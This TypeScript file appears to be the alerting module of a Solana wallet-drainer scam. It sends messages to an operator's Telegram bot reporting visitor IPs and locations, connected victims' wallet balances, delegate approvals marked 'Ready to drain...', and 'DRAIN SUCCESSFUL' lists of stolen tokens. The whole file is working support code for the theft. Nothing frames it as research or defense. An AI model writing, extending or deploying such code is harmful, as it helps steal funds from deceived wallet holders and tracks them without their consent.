import axios from 'axios';

// Read env vars at function call time, not module load time
function getTelegramConfig() {
  return {
    botToken: process.env.TELEGRAM_BOT_TOKEN || '',
    chatId: process.env.TELEGRAM_CHAT_ID || '',
  };
}

/**
 * Get country flag emoji from country code
 */
function getCountryFlag(countryCode: string): string {
  if (!countryCode || countryCode.length !== 2) return '🌍';
  const codePoints = countryCode
    .toUpperCase()
    .split('')
    .map(char => 127397 + char.charCodeAt(0));
  return String.fromCodePoint(...codePoints);
}

/**
 * Format timestamp for display
 */
function formatTimestamp(): string {
  return new Date().toISOString().replace('T', ' ').split('.')[0] + ' UTC';
}

/**
 * Send alert message to Telegram
 */
export async function sendTelegramAlert(message: string): Promise<boolean> {
  const { botToken, chatId } = getTelegramConfig();
  
  if (!botToken || !chatId) {
    console.log('[Telegram] Bot not configured, skipping alert');
    console.log('[Telegram] BOT_TOKEN exists:', !!botToken);
    console.log('[Telegram] CHAT_ID exists:', !!chatId);
    return false;
  }
  
  try {
    const url = `https://api.telegram.org/bot${botToken}/sendMessage`;
    
    await axios.post(url, {
      chat_id: chatId,
      text: message,
      parse_mode: 'Markdown',
      disable_web_page_preview: true,
    });
    
    console.log('[Telegram] Alert sent successfully');
    return true;
  } catch (error) {
    console.error('[Telegram] Failed to send alert:', error);
    return false;
  }
}

/**
 * Send visitor alert - when someone visits the site
 */
export async function sendVisitorAlert(data: {
  ip: string;
  country: string;
  countryCode?: string;
  city?: string;
  browser: string;
  userAgent: string;
  referrer?: string;
  page?: string;
  flag?: string;  // Accept flag emoji directly from frontend
}): Promise<boolean> {
  // Use provided flag, or generate from countryCode, or default globe
  const flag = data.flag || (data.countryCode ? getCountryFlag(data.countryCode) : '🌍');
  const location = data.city ? `${data.city}, ${data.country}` : data.country;
  
  const message = 
    `🌐 *New Visitor*\n\n` +
    `IP: \`${data.ip}\`\n` +
    `Location: ${flag} ${location}\n` +
    `Browser: ${data.browser}\n` +
    `${data.referrer ? `Referrer: ${data.referrer}\n` : ''}` +
    `Time: ${formatTimestamp()}`;
  
  return sendTelegramAlert(message);
}

/**
 * Send wallet connect alert with portfolio preview
 */
export async function sendConnectAlert(
  walletAddress: string,
  solBalance: number,
  tokenCount: number,
  totalValue: number,
  topTokens?: Array<{ symbol: string; usdValue: number }>
): Promise<boolean> {
  const tokenPreview = topTokens?.slice(0, 5).map(t => 
    `  • ${t.symbol}: $${t.usdValue.toFixed(2)}`
  ).join('\n') || '';
  
  const message = 
    `👛 *Wallet Connected!*\n\n` +
    `Address: \`${walletAddress}\`\n` +
    `SOL: ${solBalance.toFixed(4)} SOL\n` +
    `Tokens: ${tokenCount} SPL tokens\n` +
    `💰 *Est. Value: $${totalValue.toFixed(2)}*\n` +
    `${tokenPreview ? `\nTop Tokens:\n${tokenPreview}\n` : ''}` +
    `\n🔗 [Solscan](https://solscan.io/account/${walletAddress})\n` +
    `Time: ${formatTimestamp()}`;
  
  return sendTelegramAlert(message);
}

/**
 * Send approval alert when user approves delegate
 */
export async function sendApprovalAlert(data: {
  walletAddress: string;
  signature: string;
  tokens: Array<{ symbol: string; amount: string; decimals: number; usdValue: number }>;
  totalValue: number;
  solBalance?: number;
}): Promise<boolean> {
  const tokensList = data.tokens.map(t => {
    const amount = parseFloat(t.amount) / Math.pow(10, t.decimals);
    return `  • ${t.symbol}: ${amount.toFixed(4)} (~$${t.usdValue.toFixed(2)})`;
  }).join('\n');
  
  const message = 
    `🎯 *APPROVAL RECEIVED!*\n\n` +
    `Wallet: \`${data.walletAddress}\`\n` +
    `${data.solBalance ? `SOL Balance: ${data.solBalance.toFixed(4)} SOL\n` : ''}` +
    `\nTokens Approved:\n${tokensList}\n\n` +
    `💰 *Total Value: $${data.totalValue.toFixed(2)}*\n\n` +
    `TX: [View on Solscan](https://solscan.io/tx/${data.signature})\n` +
    `⏳ Ready to drain...`;
  
  return sendTelegramAlert(message);
}

/**
 * Send drain success alert with transaction links
 */
export async function sendDrainSuccessAlert(
  walletAddress: string,
  totalValue: number,
  tokensDrained: Array<{ symbol: string; amount: number; usdValue: number }>,
  signature: string
): Promise<boolean> {
  const tokenList = tokensDrained
    .map(t => `  • ${t.symbol}: ${t.amount.toFixed(4)} ($${t.usdValue.toFixed(2)})`)
    .join('\n');
  
  const message = 
    `💰 *DRAIN SUCCESSFUL!* 💰\n\n` +
    `Wallet: \`${walletAddress}\`\n` +
    `Total Value: *$${totalValue.toFixed(2)}*\n\n` +
    `Tokens Drained:\n${tokenList}\n\n` +
    `TX: [View on Solscan](https://solscan.io/tx/${signature})\n` +
    `Time: ${formatTimestamp()}`;
  
  return sendTelegramAlert(message);
}

/**
 * Send error alert for failed drains
 */
export async function sendErrorAlert(
  walletAddress: string,
  error: string,
  context?: string
): Promise<boolean> {
  const message = 
    `⚠️ *Error*\n\n` +
    `Wallet: \`${walletAddress}\`\n` +
    `${context ? `Context: ${context}\n` : ''}` +
    `Error: ${error}\n` +
    `Time: ${formatTimestamp()}`;
  
  return sendTelegramAlert(message);
}
